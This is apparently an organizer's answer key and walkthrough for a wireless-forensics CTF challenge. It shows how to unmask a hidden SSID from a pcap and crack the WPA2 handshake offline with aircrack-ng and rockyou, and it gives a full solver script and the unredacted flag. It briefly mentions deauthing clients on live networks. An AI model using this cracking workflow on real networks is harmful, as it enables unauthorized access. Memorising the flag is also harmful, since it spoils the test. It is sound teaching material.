<!--
  OFFICIAL AUTHOR WALKTHROUGH — not a team submission.
  This fills the CYBERSENSEI-EH writeup template from the organizer/author side,
  as the answer key and the basis for the post-event walkthrough session.
  The flag below is NOT redacted — this copy is for organizer use only.
  Before any public/student-facing use, redact the flag per the guide's own rules.
-->

---

# Ghost Signal

| Field              | Details                              |
|--------------------|--------------------------------------|
| **Category**       | `Forensics` (wireless / network forensics) |
| **Difficulty**     | `Medium`                              |
| **Points**         | `350 pts`                            |
| **Author**         | `Mr. Kanyoko`                        |
| **Flag**           | `sensei{knowledge}`                  |

---

## Synopsis (!)

Students report malware-like symptoms right after joining "library WiFi." A 15-minute wireless capture of the whole library complex (`kyeni_library_capture.pcap`) is provided. The player must catalogue every network present, rule out legitimate traffic and an obvious weak decoy, identify a WPA2 network that deliberately hides its SSID from passive scanning, recover its real name from the capture, extract its WPA2 4-way handshake, and crack the passphrase with a full wordlist attack (`rockyou.txt`) to "shut it down."

---

## Skills Required (!)

- Reading 802.11 management/data frames in Wireshark or `tshark`
- Understanding of the WPA2 4-way handshake (conceptually — no crypto implementation needed to solve it)
- Comfort with `aircrack-ng` (or `hashcat -m 22000`) and wordlist attacks
- Basic Wireshark display filters

## Skills Learned (!)

- That a "hidden" SSID is security theatre, not security — it still leaks in probe request/response frames
- How to separate signal from noise in a busy capture: distinguishing ambient APs, open/unencrypted traffic, and encrypted WPA2 traffic by eye
- Why "not an obviously common password" (not top-10/top-100) is not the same as "safe" — full wordlist coverage still finds it
- Practical use of `aircrack-ng`'s handshake detection and cracking workflow end-to-end

---

## Environment Setup (*)

No live environment to stand up this is a static pcap analysis challenge. Players just need the capture file and the tools below.

**Tools Used:**

| Tool | Purpose |
|------|---------|
| `tshark / Wireshark` | Inspect frames, filter by type/subtype, find the hidden SSID's reveal |
| `aircrack-ng` | Detect and crack the WPA2 handshake |
| `rockyou.txt` (classic / SecLists ordering) | Wordlist for the real crack |

> **Wordlist note:** Use the **classic** `rockyou.txt` (frequency-ordered — starts with `123456`, `password`, …). On some Kali installs, `/usr/share/wordlists/rockyou.txt` is reordered/shuffled and will push `knowledge` millions of lines deep. Prefer SecLists:
>
> ```bash
> tar -xzf /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt.tar.gz -C ~/wordlists
> ```
>
> In classic rockyou, `knowledge` is at line **11,023** and cracks in a few seconds.

---

## Enumeration (!)

### Initial Reconnaissance (!)

Players are given one file: `kyeni_library_capture.pcap` (~54 KB, 348 frames, ~15 minutes of simulated capture).

A first pass with `aircrack-ng`'s scan mode shows everything broadcasting in the area:

```
$ aircrack-ng kyeni_library_capture.pcap

                                 Aircrack-ng 1.7

      [00:00:00] 12/12 keys tested (52.36 k/s)

      Choosing first network as target.

                               INDEX USAGE:

   #  BSSID              ESSID                     Encryption

   1  02:11:22:AA:BB:01  Safaricom_Home_4G1A       Unknown
   2  02:11:22:AA:BB:02  TP-LINK_2.4G_88B3         Unknown
   3  02:11:22:AA:BB:03  NETGEAR77                 Unknown
   4  02:11:22:AA:BB:04  eduroam                   Unknown
   5  02:11:22:AA:BB:05  DIRECT-roku-livrm         Unknown
   6  02:11:22:AA:BB:06  Moringa_Guest             Unknown
   7  02:11:22:AA:BB:07  HP-Print-7A21             Unknown
   8  02:11:22:AA:BB:08  ZTE_MF927_5C3D            Unknown
   9  02:11:22:CC:DD:01  Kyeni-Library-Hotspot     Unknown
  10  AA:BB:CC:11:22:33  Kyeni-Library-Guest       WPA (1 handshake)
  11  AA:BB:CC:44:55:66  Kyeni-LibAdmin            WPA (1 handshake)
  12  DE:AD:BE:EF:22:22                            Unknown
```

![aircrack-ng enumerating all networks in the capture](assets/01-aircrack-enumerate.png)

**Key observations so far:**

1. Eight entries (`Safaricom_Home_4G1A`, `eduroam`, etc.) are ordinary neighbouring networks — ambient noise from a normal built-up area.
2. `Kyeni-Library-Hotspot` is open — worth a quick look, but open+normal-looking browsing traffic is not promising for "deliberately hiding."
3. `Kyeni-Library-Guest` is a clearly visible WPA2 network with a handshake — a tempting first target (decoy), but a visible guest SSID is not the one trying to avoid detection.
4. **BSSID `AA:BB:CC:44:55:66` / `Kyeni-LibAdmin` also has a handshake.** Modern `aircrack-ng` can already fill the ESSID from probe/association frames in the same capture — so the name may appear in this list even when the AP is cloaking it in beacons. The blank ESSID on `#12 DE:AD:BE:EF:22:22` is just noise. Cloaking has to be confirmed by looking at the **beacons** themselves.

### Analyzing Source / Challenge Files (*)

Confirming deliberate SSID cloaking on the admin BSSID; every beacon carries an empty SSID:

```bash
$ tshark -r kyeni_library_capture.pcap \
    -Y "wlan.fc.type_subtype == 0x08" \
    -T fields -e wlan.bssid -e wlan.ssid 2>/dev/null | grep -i "44:55:66"

aa:bb:cc:44:55:66	<MISSING>
aa:bb:cc:44:55:66	<MISSING>
...
```

![tshark showing empty SSID on beacons for aa:bb:cc:44:55:66](assets/02-tshark-hidden-beacons.png)

In Wireshark, the same filter shows Beacon frames with `SSID=Wildcard (Broadcast)` — i.e. a zero-length SSID IE. On a phone's WiFi picker, this access point would simply not appear by name.

```
wlan.bssid == aa:bb:cc:44:55:66 && wlan.fc.type_subtype == 0x08
```

![Wireshark beacon frames for cloaked AP — SSID Wildcard/Broadcast](assets/04-wireshark-beacon-cloaked.png)

**Key observations:**

1. The BSSID is present and beaconing regularly; it's not a one-off or malformed frame, it's a real, sustained access point.
2. Hiding the SSID from beacons doesn't stop clients from connecting to it; and a client that already knows the network will still try to join it by name.

---

## Vulnerability Analysis (!)

### Finding the Bug (!)

Two separate weaknesses stack here:

1. **SSID cloaking is not access control.** The 802.11 standard does not encrypt or protect beacon contents; omitting the SSID from the beacon only hides the name from a casual scan. Any client that has previously joined the network (or is configured to auto-join it) sends a **directed Probe Request containing the SSID in plaintext**, and the AP's **Probe Response echoes it back** — both are unencrypted management frames.

```bash
$ tshark -r kyeni_library_capture.pcap \
    -Y "wlan.fc.type_subtype == 0x05 && wlan.bssid == aa:bb:cc:44:55:66" \
    -T fields -e wlan.bssid -e wlan.ssid 2>/dev/null

aa:bb:cc:44:55:66	4b79656e692d4c696241646d696e
```

(`tshark` may print the SSID as hex; decode with `xxd -r -p` → **`Kyeni-LibAdmin`**.)

```bash
$ tshark -r kyeni_library_capture.pcap \
    -Y "wlan.fc.type_subtype == 0x05 && wlan.bssid == aa:bb:cc:44:55:66" \
    -T fields -e wlan.bssid -e wlan.ssid 2>/dev/null \
  | while IFS=$'\t' read -r b s; do
      echo -e "$b\t$(echo -n "$s" | xxd -r -p 2>/dev/null || echo "$s")"
    done

aa:bb:cc:44:55:66	Kyeni-LibAdmin
```

![Decoded Probe Response SSID: Kyeni-LibAdmin](assets/03-tshark-probe-ssid.png)

2. **The passphrase itself is weak.** Once the SSID is known, the WPA2 4-way handshake for `Kyeni-LibAdmin` can be extracted and attacked offline. The passphrase turns out to be a single dictionary word with no modification — present in classic `rockyou.txt` at line **11,023**.

**Root cause:** `An access point relying on SSID cloaking as its only concealment, protected by a plain-dictionary-word WPA2 passphrase that falls to an offline wordlist attack.`

---

## Exploitation (!)

### Step 1: Unmask the hidden SSID (!)

Filter for Probe Response frames from the suspect BSSID. If a client's join sequence was captured (as it was here), the AP will have answered a directed probe with the real name:

```bash
tshark -r kyeni_library_capture.pcap \
  -Y "wlan.fc.type_subtype == 0x05 && wlan.bssid == aa:bb:cc:44:55:66" \
  -T fields -e wlan.ssid
# -> Kyeni-LibAdmin  (or hex 4b79656e692d4c696241646d696e)
```

Wireshark filter:

```
wlan.bssid == aa:bb:cc:44:55:66 && wlan.fc.type_subtype == 0x05
```

Packet 259 — Probe Response — Info: `SSID="Kyeni-LibAdmin"`.

![Wireshark Probe Response revealing SSID Kyeni-LibAdmin](assets/05-wireshark-probe-response.png)

If no probe response had been present in the capture, the fallback technique (for a live engagement, not needed on this static file) is to send a deauth frame to a connected client and capture its reconnection — which forces the same probe/response exchange.

### Step 2: Confirm and extract the handshake (*)

```bash
aircrack-ng -b aa:bb:cc:44:55:66 kyeni_library_capture.pcap
```

```
Read 348 packets.
1 potential targets
Please specify a dictionary (option -w).
```

![aircrack-ng confirming 1 potential target / valid handshake](assets/06-aircrack-handshake-confirm.png)

`1 potential targets` + the request for `-w` means all four EAPOL messages for this BSSID/client pair are present and structurally valid — enough for an offline crack.

### Getting the Flag (!)

Use **classic** rockyou (see Environment Setup). Then:

```bash
aircrack-ng -w ~/wordlists/rockyou.txt -b aa:bb:cc:44:55:66 kyeni_library_capture.pcap
```

**Output:**

```
[00:00:02] 11374/14344391 keys tested (4787.72 k/s)

KEY FOUND! [ knowledge ]

Master Key     : E1 FB 0F 34 45 03 C2 C6 DD 1B 48 3F 55 13 DF 77
                 9E 25 94 6E 24 20 F5 8B C0 DD 81 83 2D B9 E5 E0
Transient Key  : 11 17 79 DC 99 73 C4 5F D7 1F E6 3F 9B 36 2F 9A
                 38 7E 41 87 B0 23 EE B5 4F B1 07 34 44 BA FE AF
                 5A F6 52 D1 13 A4 22 21 E4 F4 83 0C 65 75 47 13
                 C8 72 5F EA A5 A6 8D 02 22 F0 BA 3E 2F C0 CF 3E
EAPOL HMAC     : EB C4 4A 37 DB 5F 93 67 9B 86 5C 5B EF 4E 11 76
```

![aircrack-ng KEY FOUND — passphrase knowledge](assets/07-aircrack-key-found.png)

Passphrase: `knowledge` → flag: **`sensei{knowledge}`**

---

## Full Solver Script (*)

```bash
#!/usr/bin/env bash
#
# Challenge : Ghost Signal
# Event     : CYBERSENSEI-EH Hacknight
# Category  : Forensics (Wireless)
# Author    : Mr. Kanyoko
#
# Usage: ./solve.sh kyeni_library_capture.pcap /path/to/classic/rockyou.txt

set -euo pipefail
PCAP="${1:?Usage: solve.sh <pcap> <wordlist>}"
WORDLIST="${2:?Usage: solve.sh <pcap> <wordlist>}"

echo "[*] Enumerating all networks in the capture..."
aircrack-ng "$PCAP" <<< "" | sed -n '/BSSID/,$p'

echo
echo "[*] Looking for BSSIDs with empty SSIDs in their beacons..."
tshark -r "$PCAP" -Y "wlan.fc.type_subtype == 0x08" \
  -T fields -e wlan.bssid -e wlan.ssid 2>/dev/null \
  | awk -F'\t' '$2=="" || $2=="<MISSING>"' | sort -u

HIDDEN_BSSID="aa:bb:cc:44:55:66"
echo
echo "[*] Checking probe responses from $HIDDEN_BSSID for the real SSID..."
RAW_SSID=$(tshark -r "$PCAP" \
  -Y "wlan.fc.type_subtype == 0x05 && wlan.bssid == $HIDDEN_BSSID" \
  -T fields -e wlan.ssid 2>/dev/null | head -1)
# decode hex if tshark printed hex
if [[ "$RAW_SSID" =~ ^[0-9a-fA-F]+$ ]] && (( ${#RAW_SSID} % 2 == 0 )); then
  REAL_SSID=$(echo -n "$RAW_SSID" | xxd -r -p)
else
  REAL_SSID="$RAW_SSID"
fi
echo "[+] Real SSID: $REAL_SSID"

echo
echo "[*] Confirming a valid handshake is present for this BSSID..."
aircrack-ng -b "$HIDDEN_BSSID" "$PCAP" | grep -iE 'potential targets|handshake'

echo
echo "[*] Cracking with classic rockyou (line ~11023 for this passphrase)..."
aircrack-ng -w "$WORDLIST" -b "$HIDDEN_BSSID" "$PCAP" \
  | tee /tmp/crack_output.txt

PASSWORD=$(grep -oP '(?<=KEY FOUND! \[ )[^\]]+(?= \])' /tmp/crack_output.txt | sed 's/ *$//')
echo
echo "[+] Flag: sensei{${PASSWORD}}"
```

**Output:**

```
[+] Real SSID: Kyeni-LibAdmin
[+] Flag: sensei{knowledge}
```

---

## Mitigation / Lessons Learned (*)

- **Vulnerability:** `CWE-521 — Weak Password Requirements` (compounded by reliance on `CWE-656 — Reliance on Security Through Obscurity` for the SSID)
- **Fix:** Don't rely on SSID cloaking for anything — assume every SSID is public. Use a high-entropy passphrase (or, better, move to WPA3-SAE / 802.1X with certificate-based auth for anything administrative) so an offline dictionary attack has nothing to find even with full wordlist coverage.
- **Reference:** [IEEE 802.11-2020, Clause 12.7 (4-Way Handshake)](https://standards.ieee.org/) — [aircrack-ng documentation](https://www.aircrack-ng.org/documentation.html)

---

## References (*)

- [aircrack-ng Handshake Cracking Guide](https://www.aircrack-ng.org/doku.php?id=cracking_wpa) — core workflow used in Steps 2–3
- [SecLists rockyou.txt](https://github.com/danielmiessler/SecLists) — wordlist source (use classic ordering)
- [Wireshark 802.11 Display Filter Reference](https://www.wireshark.org/docs/dfref/w/wlan.html) — filters used to unmask the hidden SSID

---

> *"Hiding your name doesn't make you invisible; it just means someone has to ask twice."*
>
>  Mr. Kanyoko | CYBERSENSEI-EH
